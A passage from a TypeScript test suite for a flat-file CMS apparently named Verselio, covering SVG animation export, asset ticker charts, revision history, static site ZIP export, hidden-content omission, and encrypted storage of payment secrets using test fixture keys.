  assert.ok(svg.includes('stroke-dasharray: 520') && svg.includes('stroke-dashoffset: 520'), 'Exported SVG must include draw-path CSS keyframes');
  assert.ok(svg.includes('drop-shadow(0 0 10px #38bdf8)'), 'Exported SVG must apply raster CSS filter');
  assert.ok(svg.includes('mix-blend-mode:screen'), 'Exported SVG must apply blend mode');
  assert.ok(svg.includes('opacity: 0.6') && svg.includes('opacity: 0.75'), 'Exported SVG must apply layerOpacity transparency multiplier');
  assert.ok(svg.includes('<image href="https://example.com/asset.jpg"'), 'Exported SVG must render selectable Media Library image layers');
  assert.ok(!svg.includes('#ef4444'), 'Hidden timeline layers must be omitted from static export');
});

test('Bank & Crypto Asset Ticker uses smooth Catmull-Rom cubic Bezier splines and supports single vs multiple asset display modes', async () => {
  const {
    buildSmoothSvgSplinePath,
    buildSmoothSvgAreaPath,
    createDefaultAssetTickerConfig,
    renderAssetHistoryChartSvg,
    renderSparklineSvg,
    resolveDisplayedAssets,
  } = await import('../src/utils/assetTicker');

  const samplePts = [
    { x: 10, y: 80 },
    { x: 60, y: 40 },
    { x: 110, y: 60 },
    { x: 160, y: 20 },
  ];
  const smoothPath = buildSmoothSvgSplinePath(samplePts);
  assert.ok(smoothPath.startsWith('M 10.0 80.0') && smoothPath.includes(' C '), 'Smooth spline must emit cubic Bezier C commands');
  const smoothArea = buildSmoothSvgAreaPath(samplePts, 100);
  assert.ok(smoothArea.includes(' C ') && smoothArea.endsWith('Z'), 'Smooth area must close cubic Bezier curve');

  const cfg = createDefaultAssetTickerConfig();
  const chartSvg = renderAssetHistoryChartSvg(cfg.assets[0], '1M', '#2563eb');
  assert.ok(chartSvg.includes('<path d="M ') && chartSvg.includes(' C '), 'History chart must render smooth cubic Bezier path');
  assert.ok(!chartSvg.includes('<polyline'), 'History chart must not fall back to jagged polyline');

  const sparkSvg = renderSparklineSvg(cfg.assets[0].sparkline, '#10b981');
  assert.ok(sparkSvg.includes('<path') && sparkSvg.includes('d="M ') && sparkSvg.includes(' C ') && !sparkSvg.includes('<polyline'), 'Sparkline must render smooth Bezier path');

  // Single asset display mode
  const singleCfg = {
    ...cfg,
    displayMode: 'single' as const,
    singleAssetId: cfg.assets[1].id,
  };
  const resolvedSingle = resolveDisplayedAssets(singleCfg);
  assert.equal(resolvedSingle.length, 1);
  assert.equal(resolvedSingle[0].id, cfg.assets[1].id);

  const singleHtml = renderBlocksToStaticHtml([
    { id: 'b-at-single', type: 'asset_ticker', data: { assetTicker: singleCfg } },
  ]);
  assert.ok(singleHtml.includes('data-display-mode="single"'), 'Single mode attribute must be emitted');
  assert.ok(singleHtml.includes('vsl-at-grid is-single'), 'Single mode grid class must be emitted');
  assert.ok(!singleHtml.includes('vsl-at-filters'), 'Category filter bar must be hidden in single-asset mode');
  assert.ok(!singleHtml.includes('data-at-chart-select="true"'), 'Multi-asset chart switcher must be hidden in single-asset mode');

  // Multiple asset display mode
  const multiCfg = { ...cfg, displayMode: 'multiple' as const };
  const resolvedMulti = resolveDisplayedAssets(multiCfg);
  assert.ok(resolvedMulti.length > 1);
  const multiHtml = renderBlocksToStaticHtml([
    { id: 'b-at-multi', type: 'asset_ticker', data: { assetTicker: multiCfg } },
  ]);
  assert.ok(multiHtml.includes('data-display-mode="multiple"'));
  assert.ok(multiHtml.includes('vsl-at-filters'), 'Category filter bar must render in multiple-asset mode');
});

test('Page and Post Save & Publish and Rewrite & Validate persist revisions non-destructively and support revision note updates', async () => {
  const { startVerselioServer } = await import('./verselioServer');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-rev-test-'));
  const prevPass = process.env.VERSELIO_ADMIN_PASSWORD;
  process.env.VERSELIO_ADMIN_PASSWORD = 'RevTest#2026!Strong';
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const base = srv.url;
    const loginRes = await fetch(`${base}/api/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'admin', password: 'RevTest#2026!Strong' }),
    });
    assert.equal(loginRes.status, 200);
    const loginBody = (await loginRes.json()) as { token?: string };
    const authHeaders = {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${loginBody.token || ''}`,
    };
    assert.ok(loginBody.token && loginBody.token.length > 10, 'Session Bearer token must be issued');

    // Create a Page -> Revision #1 must be seeded
    const createPageRes = await fetch(`${base}/api/pages`, {
      method: 'POST',
      headers: authHeaders,
      body: JSON.stringify({
        title: 'Editorial Charter',
        slug: 'editorial-charter',
        status: 'published',
        contentMarkdown: 'Initial charter body.',
        revisionNote: 'Initial page creation',
      }),
    });
    assert.equal(createPageRes.status, 200);
    const createdPage = (await createPageRes.json()).page;
    assert.equal(createdPage.revisionCounter, 1);
    assert.equal(createdPage.revisions.length, 1);
    assert.equal(createdPage.revisions[0].note, 'Initial page creation');

    // Update Page while intentionally passing stale revisions: [] -> server must preserve history & increment to Rev #2
    const updatePageRes = await fetch(`${base}/api/pages/${createdPage.id}`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({
        ...createdPage,
        contentMarkdown: 'Updated charter body after Rewrite & Validate.',
        revisions: [],
        revisionCounter: 1,
        revisionNote: 'Rewrite & Validate',
      }),
    });
    assert.equal(updatePageRes.status, 200);
    const updatedPage = (await updatePageRes.json()).page;
    assert.equal(updatedPage.revisionCounter, 2, 'Page revisionCounter must increment to 2');
    assert.equal(updatedPage.revisions.length, 2, 'Server must prepend revision instead of overwriting history');
    assert.equal(updatedPage.revisions[0].note, 'Rewrite & Validate');
    assert.equal(updatedPage.revisions[1].note, 'Initial page creation');

    // Edit revision notes via PUT /api/pages/:id/revisions
    const editedRevs = updatedPage.revisions.map((r: any, i: number) =>
      i === 0 ? { ...r, note: 'Reviewed & Approved' } : r
    );
    const revNoteRes = await fetch(`${base}/api/pages/${createdPage.id}/revisions`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({ revisions: editedRevs }),
    });
    assert.equal(revNoteRes.status, 200);
    const revNoteState = (await revNoteRes.json()).state;
    const revNotePage = revNoteState.pages.find((p: any) => p.id === createdPage.id);
    assert.equal(revNotePage.revisions[0].note, 'Reviewed & Approved');

    // Same non-destructive revision check for Posts
    const createPostRes = await fetch(`${base}/api/posts`, {
      method: 'POST',
      headers: authHeaders,
      body: JSON.stringify({
        title: 'Fresh Studio Dispatch',
        slug: 'fresh-studio-dispatch',
        status: 'published',
        contentMarkdown: 'Dispatch draft one.',
        revisionNote: 'Initial publish',
      }),
    });
    assert.equal(createPostRes.status, 200);
    const createdPost = (await createPostRes.json()).post;
    assert.equal(createdPost.revisionCounter, 1);
    assert.equal(createdPost.revisions.length, 1);

    const updatePostRes = await fetch(`${base}/api/posts/${createdPost.id}`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({
        ...createdPost,
        contentMarkdown: 'Dispatch draft two validated.',
        revisions: [],
        revisionNote: 'Rewrite & Validate',
      }),
    });
    assert.equal(updatePostRes.status, 200);
    const updatedPost = (await updatePostRes.json()).post;
    assert.equal(updatedPost.revisionCounter, 2);
    assert.equal(updatedPost.revisions.length, 2);
    assert.equal(updatedPost.revisions[0].note, 'Rewrite & Validate');
  } finally {
    if (srv) await srv.close();
    if (prevPass === undefined) delete process.env.VERSELIO_ADMIN_PASSWORD;
    else process.env.VERSELIO_ADMIN_PASSWORD = prevPass;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Home page edits render on index.html, newly created Pages/Posts appear in nav, static preview build & ZIP export, and deleted pages are pruned', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-home-zip-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();

    // Modify existing Home page (slug: 'index') and add a new published Page + Post
    const homeMarker = 'VERIFIED_HOME_EDITION_2026';
    const nextPages = state.pages.map((p) =>
      p.slug === 'index'
        ? {
            ...p,
            editorMode: 'blocks' as const,
            blocks: [
              ...(p.blocks || []),
              { id: 'b-home-marker', type: 'heading' as const, data: { level: 2 as const, text: homeMarker } },
            ],
          }
        : p
    );
    const basePage = state.pages[0];
    nextPages.push({
      ...basePage,
      id: 'page-manifesto',
      title: 'Studio Manifesto',
      slug: 'studio-manifesto',
      excerpt: 'Independent publishing manifesto.',
      contentMarkdown: 'Manifesto body text.',
      contentHtml: '<p>Manifesto body text.</p>',
      blocks: [{ id: 'b-man-1', type: 'paragraph' as const, data: { text: 'Manifesto block rendered cleanly.' } }],
      editorMode: 'blocks',
      status: 'published',
      order: nextPages.length,
    });
    const basePost = state.posts[0];
    const nextPosts = [
      ...state.posts,
      {
        ...basePost,
        id: 'post-fresh',
        title: 'Fresh Dispatch 2026',
        slug: 'fresh-dispatch-2026',
        excerpt: 'Fresh dispatch summary.',
        contentMarkdown: 'Fresh dispatch body.',
        contentHtml: '<p>Fresh dispatch body.</p>',
        blocks: [{ id: 'b-fd-1', type: 'paragraph' as const, data: { text: 'Fresh dispatch rendered inside post.' } }],
        editorMode: 'blocks' as const,
        status: 'published' as const,
        order: state.posts.length,
      },
    ];

    const enriched = { ...state, pages: nextPages, posts: nextPosts };
    const { zipBuffer } = await buildStaticSiteZip(enriched, store.dirs.publicBuild);
    const zip = await JSZip.loadAsync(zipBuffer);

    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const manifestoHtml = (await zip.file('studio-manifesto.html')?.async('string')) || '';
    const postHtml = (await zip.file('posts/fresh-dispatch-2026.html')?.async('string')) || '';

    assert.ok(indexHtml.includes(homeMarker), 'Home page edits must appear in exported index.html');
    assert.ok(indexHtml.includes('studio-manifesto.html'), 'Newly created published Page must auto-link in site navigation');
    assert.ok(indexHtml.includes('fresh-dispatch-2026.html'), 'Newly created published Post must appear on index.html');
    assert.ok(manifestoHtml.includes('Manifesto block rendered cleanly.'), 'New page HTML must be in ZIP export');
    assert.ok(postHtml.includes('Fresh dispatch rendered inside post.'), 'New post HTML must be in ZIP export');
    assert.ok(fs.existsSync(path.join(store.dirs.publicBuild, 'studio-manifesto.html')), 'New page HTML must be written to public preview build');
    assert.ok(fs.existsSync(path.join(store.dirs.publicBuild, 'posts', 'fresh-dispatch-2026.html')), 'New post HTML must be written to public preview build');

    // Delete the page and rebuild -> stale HTML must be pruned from publicBuild
    const prunedState = {
      ...enriched,
      pages: enriched.pages.filter((p) => p.id !== 'page-manifesto'),
    };
    await buildStaticSiteZip(prunedState, store.dirs.publicBuild);
    assert.equal(
      fs.existsSync(path.join(store.dirs.publicBuild, 'studio-manifesto.html')),
      false,
      'Deleted page HTML must be pruned from public build directory'
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Animator mouse-drawn vector paths compute smooth geometry and export CSS offset-path animation motion paths', async () => {
  const {
    buildVectorPathFromPoints,
    computePathBounds,
    samplePointOnPathPoints,
  } = await import('../src/utils/visualBlocks');
  const { renderAnimationToStaticSvg } = await import('../src/utils/content');

  const rawPts = [
    { x: 60, y: 180 },
    { x: 200, y: 60 },
    { x: 360, y: 200 },
    { x: 520, y: 90 },
  ];
  const bounds = computePathBounds(rawPts);
  assert.equal(bounds.minX, 60);
  assert.equal(bounds.minY, 60);
  assert.equal(bounds.width, 460);
  assert.equal(bounds.height, 140);

  const smoothOpen = buildVectorPathFromPoints(bounds.localPoints, false, true);
  assert.ok(smoothOpen.startsWith('M 0.0 120.0') && smoothOpen.includes(' C ') && !smoothOpen.endsWith('Z'));
  const straightClosed = buildVectorPathFromPoints(bounds.localPoints, true, false);
  assert.ok(straightClosed.includes(' L ') && straightClosed.endsWith('Z'));

  const startSample = samplePointOnPathPoints(rawPts, 0, false, true);
  const endSample = samplePointOnPathPoints(rawPts, 1, false, true);
  assert.ok(Math.abs(startSample.x - 60) < 1 && Math.abs(startSample.y - 180) < 1);
  assert.ok(Math.abs(endSample.x - 520) < 1 && Math.abs(endSample.y - 90) < 1);

  const svg = renderAnimationToStaticSvg({
    id: 'anim-motion-path',
    name: 'Mouse Path Motion',
    width: 600,
    height: 300,
    fps: 30,
    durationMs: 3000,
    background: '#0b1020',
    triggers: [],
    updatedAt: new Date().toISOString(),
    layers: [
      {
        id: 'guide-path',
        name: 'Vector Path 1',
        shape: 'path',
        fill: 'none',
        stroke: '#38bdf8',
        width: bounds.width,
        height: bounds.height,
        pathData: smoothOpen,
        pathPoints: bounds.localPoints,
        pathClosed: false,
        pathSmooth: true,
        isMotionGuideOnly: true,
        keyframes: [{ timeMs: 0, x: bounds.minX, y: bounds.minY, scale: 1, rotation: 0, opacity: 1 }],
      },
      {
        id: 'runner-badge',
        name: 'Orbiter',
        shape: 'circle',
        fill: '#f59e0b',
        stroke: '#ffffff',
        width: 36,
        height: 36,
        motionPathLayerId: 'guide-path',
        motionPathAutoOrient: true,
        motionPathReverse: false,
        keyframes: [
          { timeMs: 0, x: 0, y: 0, scale: 1, rotation: 0, opacity: 1 },
          { timeMs: 3000, x: 0, y: 0, scale: 1, rotation: 0, opacity: 1 },
        ],
      },
    ],
  });

  assert.ok(!svg.includes('stroke="#38bdf8"'), 'Motion-guide-only vector path layer must be omitted from rendered SVG');
  assert.ok(svg.includes('offset-path: path("M 60.0 180.0'), 'Layer bound to motionPathLayerId must export stage-space CSS offset-path');
  assert.ok(svg.includes('offset-rotate: auto'), 'Auto-orient motion path must emit offset-rotate: auto');
  assert.ok(svg.includes('offset-distance: 0%') && svg.includes('offset-distance: 100%'), 'Motion path keyframes must animate offset-distance from 0% to 100%');
});

test('Nested blocks inside Layout Grid columns and Resizable Box render to static HTML5 and are detected by export analyzers', async () => {
  const { analyzeExportFeatures, analyzeDeepVaultExport } = await import('../src/utils/exportAnalyzer');
  const { createDefaultPollBlock } = await import('../src/utils/interactiveBlocks');
  const { createDefaultStockTickerConfig } = await import('../src/utils/stockTicker');
  const { createDefaultLayoutGrid, createDefaultResizableBox, createDefaultShareButtons, SHARE_NETWORK_META } =
    await import('../src/utils/advancedBlocks');

  // Twitter/X share button must use readable grey, not black
  assert.equal(SHARE_NETWORK_META.x.color.toLowerCase(), '#64748b');
  const shareHtml = renderBlocksToStaticHtml([
    { id: 'b-share-grey', type: 'share_buttons', data: { shareButtons: createDefaultShareButtons() } },
  ]);
  assert.ok(shareHtml.includes('vsl-share-btn'), 'Share buttons must render');
  assert.ok(shareHtml.includes('#64748b'), 'Twitter/X share button must render readable grey color');

  const grid = createDefaultLayoutGrid();
  grid.columns[0].blocks = [
    {
      id: 'nested-poll-1',
      type: 'poll',
      data: {
        pollBlock: {
          ...createDefaultPollBlock(),
          pollId: 'poll-nested-grid',
          question: 'Nested Grid Poll Question?',
        },
      },
    },
  ];

  const rbox = createDefaultResizableBox();
  rbox.blocks = [
    {
      id: 'nested-stock-1',
      type: 'stock_ticker',
      data: {
        stockTicker: createDefaultStockTickerConfig(),
      },
    },
  ];

  const rendered = renderBlocksToStaticHtml([
    { id: 'b-grid-parent', type: 'layout_grid', data: { layoutGrid: grid } },
    { id: 'b-rbox-parent', type: 'resizable_box', data: { resizableBox: rbox } },
  ]);
  assert.ok(rendered.includes('Nested Grid Poll Question?'), 'Nested poll block inside Layout Grid column must render');
  assert.ok(rendered.includes('vsl-poll'), 'Nested poll markup must appear in static HTML5');
  assert.ok(rendered.includes('vsl-st-chg'), 'Nested stock ticker inside Resizable Box must render');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-nested-audit-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();

    // Seed state must have 0 scheduled posts (scheduled feature suppressed for posts)
    assert.equal(
      state.posts.filter((p) => (p.status as string) === 'scheduled').length,
      0,
      'Seed vault must not contain scheduled posts'
    );

    const enriched = {
      ...state,
      pages: state.pages.map((p, idx) =>
        idx === 0
          ? {
              ...p,
              editorMode: 'blocks' as const,
              blocks: [
                ...(p.blocks || []),
                { id: 'b-grid-parent', type: 'layout_grid' as const, data: { layoutGrid: grid } },
                { id: 'b-rbox-parent', type: 'resizable_box' as const, data: { resizableBox: rbox } },
              ],
            }
          : p
      ),
    };

    const manifest = analyzeExportFeatures(enriched);
    assert.equal(manifest.hasPollBlock, true, 'Analyzer must detect nested poll inside layout_grid');
    assert.equal(manifest.hasStockTicker, true, 'Analyzer must detect nested stock_ticker inside resizable_box');

    const deepAudit = analyzeDeepVaultExport(enriched);
    assert.equal(deepAudit.sections.length, 6, 'Deep vault export audit must inspect all 6 sections');
    assert.ok(deepAudit.nestedBlocksCount >= 2, 'Deep audit must count nested blocks inside layout_grid and resizable_box');
    const enabledCount = enriched.plugins.filter((pl) => pl.enabled).length;
    assert.equal(
      deepAudit.enabledPlugins.length,
      enabledCount,
      'Every enabled plugin must be reported for publishing in export'
    );
    assert.ok(
      deepAudit.enabledPlugins.every((pl) => pl.published === true),
      'Every enabled plugin must be marked published: true'
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Suppressed post scheduling, Rewrite & Validate revisions, and live /site-preview sync on Save & Publish', async () => {
  const { startVerselioServer } = await import('./verselioServer');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-live-sync-'));
  const prevPass = process.env.VERSELIO_ADMIN_PASSWORD;
  process.env.VERSELIO_ADMIN_PASSWORD = 'SyncTest#2026!Strong';
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const base = srv.url;
    const loginRes = await fetch(`${base}/api/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'admin', password: 'SyncTest#2026!Strong' }),
    });
    assert.equal(loginRes.status, 200);
    const { token } = (await loginRes.json()) as { token: string };
    const authHeaders = {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${token}`,
    };

    // Creating a post with status='scheduled' must be normalized to 'draft' with no scheduledAt
    const schedRes = await fetch(`${base}/api/posts`, {
      method: 'POST',
      headers: authHeaders,
      body: JSON.stringify({
        title: 'Suppressed Schedule Test',
        slug: 'suppressed-schedule-test',
        status: 'scheduled',
        scheduledAt: '2028-01-01T12:00:00Z',
        editorMode: 'blocks',
        blocks: [{ id: 'b-s-1', type: 'paragraph', data: { text: 'Initial block text.' } }],
      }),
    });
    assert.equal(schedRes.status, 200);
    const schedPost = (await schedRes.json()).post;
    assert.equal(schedPost.status, 'draft', 'Scheduled post status must be normalized to draft');
    assert.equal(schedPost.scheduledAt, undefined, 'scheduledAt must be stripped on posts');

    // Save & Publish with modified blocks -> must create Rev #2 AND immediately render into /site-preview
    const marker1 = 'LIVE_PREVIEW_SYNC_MARKER_ALPHA_2026';
    const pubRes = await fetch(`${base}/api/posts/${schedPost.id}`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({
        ...schedPost,
        title: 'Live Synced Article',
        status: 'published',
        editorMode: 'blocks',
        blocks: [{ id: 'b-s-1', type: 'paragraph', data: { text: marker1 } }],
        revisionNote: 'Save & Publish',
      }),
    });
    assert.equal(pubRes.status, 200);
    const pubPost = (await pubRes.json()).post;
    assert.equal(pubPost.revisionCounter, 2, 'Save & Publish must increment revisionCounter');
    assert.equal(pubPost.revisions.length, 2, 'Save & Publish must append a new revision');

    const previewRes1 = await fetch(`${base}/site-preview/posts/suppressed-schedule-test.html`);
    assert.equal(previewRes1.status, 200, 'Saved published post must immediately exist in /site-preview');
    assert.ok(
      (previewRes1.headers.get('cache-control') || '').includes('no-store'),
      '/site-preview must send Cache-Control: no-store to prevent stale iframe cache'
    );
    const previewHtml1 = await previewRes1.text();
    assert.ok(previewHtml1.includes(marker1), 'Published post block edit must render immediately in /site-preview');

    // Rewrite & Validate -> must create Rev #3 with unique ID AND update /site-preview immediately
    const marker2 = 'REWRITE_VALIDATE_MARKER_BETA_2026';
    const rwRes = await fetch(`${base}/api/posts/${schedPost.id}`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({
        ...pubPost,
        blocks: [{ id: 'b-s-1', type: 'paragraph', data: { text: marker2 } }],
        revisionNote: 'Rewrite & Validate',
      }),
    });
    assert.equal(rwRes.status, 200);
    const rwPost = (await rwRes.json()).post;
    assert.equal(rwPost.revisionCounter, 3, 'Rewrite & Validate must create revision #3');
    assert.equal(rwPost.revisions.length, 3, 'Rewrite & Validate must append revision #3');
    const revIds = new Set(rwPost.revisions.map((r: { id: string }) => r.id));
    assert.equal(revIds.size, 3, 'Every revision must have a unique ID');

    const previewRes2 = await fetch(`${base}/site-preview/posts/suppressed-schedule-test.html`);
    assert.equal(previewRes2.status, 200);
    const previewHtml2 = await previewRes2.text();
    assert.ok(previewHtml2.includes(marker2), 'Rewrite & Validate edit must immediately render in /site-preview');
    assert.ok(!previewHtml2.includes(marker1), 'Old block text must not remain stale in /site-preview');

    // Build-static endpoint must return vaultVersion and detailed summary
    const buildRes = await fetch(`${base}/api/export/build-static`, {
      method: 'POST',
      headers: authHeaders,
    });
    assert.equal(buildRes.status, 200);
    const buildJson = (await buildRes.json()) as {
      builtFiles: string[];
      vaultVersion: number;
      summary: { publishedPostsCount: number; publishedPagesCount: number; enabledPluginIds: string[] };
    };
    assert.ok(Array.isArray(buildJson.builtFiles) && buildJson.builtFiles.length > 0);
    assert.ok(buildJson.vaultVersion >= 1);
    assert.ok(buildJson.summary.publishedPostsCount >= 1);
    assert.ok(buildJson.summary.publishedPagesCount >= 1);
    assert.ok(Array.isArray(buildJson.summary.enabledPluginIds));
  } finally {
    if (srv) await srv.close();
    if (prevPass === undefined) delete process.env.VERSELIO_ADMIN_PASSWORD;
    else process.env.VERSELIO_ADMIN_PASSWORD = prevPass;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Hide Pages, Posts, and Store completely omits hidden items from exported CMS code and blocks public store checkout', async () => {
  const { startVerselioServer } = await import('./verselioServer');
  const { analyzeDeepVaultExport, analyzeExportFeatures } = await import('../src/utils/exportAnalyzer');
  const { buildJsonFeed11 } = await import('../src/utils/jsonExport');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-hidden-items-'));
  const prevPass = process.env.VERSELIO_ADMIN_PASSWORD;
  process.env.VERSELIO_ADMIN_PASSWORD = 'HiddenTest#2026!Strong';
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const initial = cms.getState();
    const publishedPosts = initial.posts.filter((p) => p.status === 'published');
    const publishedPages = initial.pages.filter((p) => p.status === 'published' && p.slug !== 'index' && !p.is404);
    assert.ok(publishedPosts.length >= 2, 'Expected at least 2 seeded published posts');
    assert.ok(publishedPages.length >= 2, 'Expected at least 2 seeded non-index published pages');

    const hiddenPost = publishedPosts[0];
    const visiblePost = publishedPosts[1];
    const hiddenPage = publishedPages[0];
    const visiblePage = publishedPages[1];

    cms.updateState((s) => {
      const p = s.posts.find((item) => item.id === hiddenPost.id);
      if (p) p.hidden = true;
      const pg = s.pages.find((item) => item.id === hiddenPage.id);
      if (pg) pg.hidden = true;
      s.siteSettings.storeHidden = true;
    });

    const state = cms.getState();
    const { zipBuffer } = await buildStaticSiteZip(state);
    const zip = await JSZip.loadAsync(zipBuffer);

    // Hidden Post & Page HTML files must not exist
    assert.equal(zip.file(`posts/${hiddenPost.slug}.html`), null, 'Hidden post HTML file must not be generated');
    assert.ok(zip.file(`posts/${visiblePost.slug}.html`), 'Visible post HTML file must still be generated');
    assert.equal(zip.file(`${hiddenPage.slug}.html`), null, 'Hidden page HTML file must not be generated');
    assert.ok(zip.file(`${visiblePage.slug}.html`), 'Visible page HTML file must still be generated');

    // Hidden Store files must not exist
    assert.equal(zip.file('store.html'), null, 'store.html must not be generated when Store is hidden');
    assert.equal(zip.file('store-data.json'), null, 'store-data.json must not be generated when Store is hidden');

    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const rssXml = (await zip.file('rss.xml')?.async('string')) || '';
    const sitemapXml = (await zip.file('sitemap.xml')?.async('string')) || '';
    const searchJson = (await zip.file('search-index.json')?.async('string')) || '';
    const siteFxJs = (await zip.file('assets/site-fx.js')?.async('string')) || '';
    const jsonFeed = buildJsonFeed11(state);

    // Verify hidden post omitted everywhere
    assert.ok(!indexHtml.includes(hiddenPost.slug), 'index.html must not link to hidden post');
    assert.ok(!rssXml.includes(hiddenPost.slug), 'rss.xml must not include hidden post');
    assert.ok(!sitemapXml.includes(hiddenPost.slug), 'sitemap.xml must not include hidden post');
    assert.ok(!searchJson.includes(hiddenPost.slug), 'search-index.json must not index hidden post');
    const feedItems = (Array.isArray(jsonFeed.items) ? jsonFeed.items : []) as Array<{ url?: string }>;
    assert.ok(!feedItems.some((item) => String(item.url || '').includes(hiddenPost.slug)), 'JSON Feed must not include hidden post');

    // Verify hidden page omitted everywhere
    assert.ok(!indexHtml.includes(`${hiddenPage.slug}.html`), 'index.html nav must not link to hidden page');
    assert.ok(!sitemapXml.includes(`${hiddenPage.slug}.html`), 'sitemap.xml must not include hidden page');
    assert.ok(!searchJson.includes(`${hiddenPage.slug}.html`), 'search-index.json must not index hidden page');

    // Verify hidden store omitted everywhere
    assert.ok(!indexHtml.includes('href="store.html"'), 'index.html header must not include Store link when hidden');
    assert.ok(!sitemapXml.includes('store.html'), 'sitemap.xml must not include store.html when hidden');
    assert.ok(!searchJson.includes('store.html'), 'search-index.json must not index store products when hidden');
    assert.ok(!siteFxJs.includes('data-vsl-store-root'), 'assets/site-fx.js must omit store runtime when Store is hidden');

    // Analyzer reflects hidden store and excludes hidden entries
    const features = analyzeExportFeatures(state);
    assert.equal(features.hasPublishedStore, false, 'Export analyzer must report inactive store when storeHidden=true');
    const deep = analyzeDeepVaultExport(state);
    assert.ok(deep.preflightNotes.some((n) => n.toLowerCase().includes('hidden')), 'Deep audit should note hidden entries/store');

    // Public storefront checkout returns 403 when Store is hidden
    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const pubCheckout = await fetch(`${srv.url}/api/store/checkout`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        source: 'public-store',
        gatewayId: 'stripe',
        customerName: 'Alice',
        customerEmail: 'alice@example.com',
        items: [{ productId: state.products[0].id, quantity: 1 }],
      }),
    });
    assert.equal(pubCheckout.status, 403, 'Public storefront checkout must return 403 when storeHidden=true');
  } finally {
    if (srv) await srv.close();
    if (prevPass === undefined) delete process.env.VERSELIO_ADMIN_PASSWORD;
    else process.env.VERSELIO_ADMIN_PASSWORD = prevPass;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Quantum-resistant per-gateway encryption for Stripe, PayPal, and Shopify + signed idempotent checkout transactions', async () => {
  const { startVerselioServer } = await import('./verselioServer');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-pq-pay-'));
  const prevPass = process.env.VERSELIO_ADMIN_PASSWORD;
  process.env.VERSELIO_ADMIN_PASSWORD = 'PqPay#2026!VaultStrong';
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const stripeSec = 'sk_test_51QuantumSealedStripe9911';
    const paypalSec = 'EPaypalQuantumSealedSecret7722';
    const shopifySec = 'shpat_QuantumSealedShopify5533';

    cms.savePaymentSecrets({
      stripeSecretKey: stripeSec,
      paypalClientSecret: paypalSec,
      shopifyStorefrontToken: shopifySec,
      updatedAt: new Date().toISOString(),
    });

    // Disk file must be PQ-encrypted (outer vsl-pq1 ML-KEM-768+AES-256-GCM wrapping inner per-gateway vsl-pq-pay1 envelopes) with ZERO plaintext leaks
    const vaultFile = path.join(tmpDir, 'config', 'payment-secrets.vsl.pq');
    const rawDisk = fs.readFileSync(vaultFile, 'utf8');
    assert.ok(!rawDisk.includes(stripeSec), 'Disk vault must never contain plaintext Stripe secret');
    assert.ok(!rawDisk.includes(paypalSec), 'Disk vault must never contain plaintext PayPal secret');
    assert.ok(!rawDisk.includes(shopifySec), 'Disk vault must never contain plaintext Shopify token');
    const parsedDisk = JSON.parse(rawDisk) as {
      v: string;
      alg: string;
      kemCt: string;
      iv: string;
      tag: string;
      data: string;
    };
    assert.equal(parsedDisk.v, 'vsl-pq1');
    assert.equal(parsedDisk.alg, 'ML-KEM-768+AES-256-GCM');
    assert.ok(parsedDisk.kemCt && parsedDisk.iv && parsedDisk.tag && parsedDisk.data);

    // Non-decrypting status endpoint reports per-gateway PQ seal flags
    const status = cms.getPaymentSecretsStatus();
    assert.equal(status.stripePqSealed, true);
    assert.equal(status.paypalPqSealed, true);
    assert.equal(status.shopifyPqSealed, true);
    assert.equal(status.decryptOnTransactionOnly, true);
    assert.equal(status.pqAlgorithm, 'ML-KEM-768+AES-256-GCM');
    assert.ok(!JSON.stringify(status).includes(stripeSec));
    assert.ok(!JSON.stringify(status).includes(paypalSec));
    assert.ok(!JSON.stringify(status).includes(shopifySec));

    // Ephemeral decryption works per-gateway inside transaction scope
    const decStripe = await cms.withDecryptedPaymentSecret('stripe', (ctx) => ctx);
    const decPaypal = await cms.withDecryptedPaymentSecret('paypal', (ctx) => ctx);
    const decShopify = await cms.withDecryptedPaymentSecret('shopify', (ctx) => ctx);
    assert.equal(decStripe.secret, stripeSec);
    assert.equal(decStripe.pqSealed, true);
    assert.equal(decPaypal.secret, paypalSec);
    assert.equal(decPaypal.pqSealed, true);
    assert.equal(decShopify.secret, shopifySec);
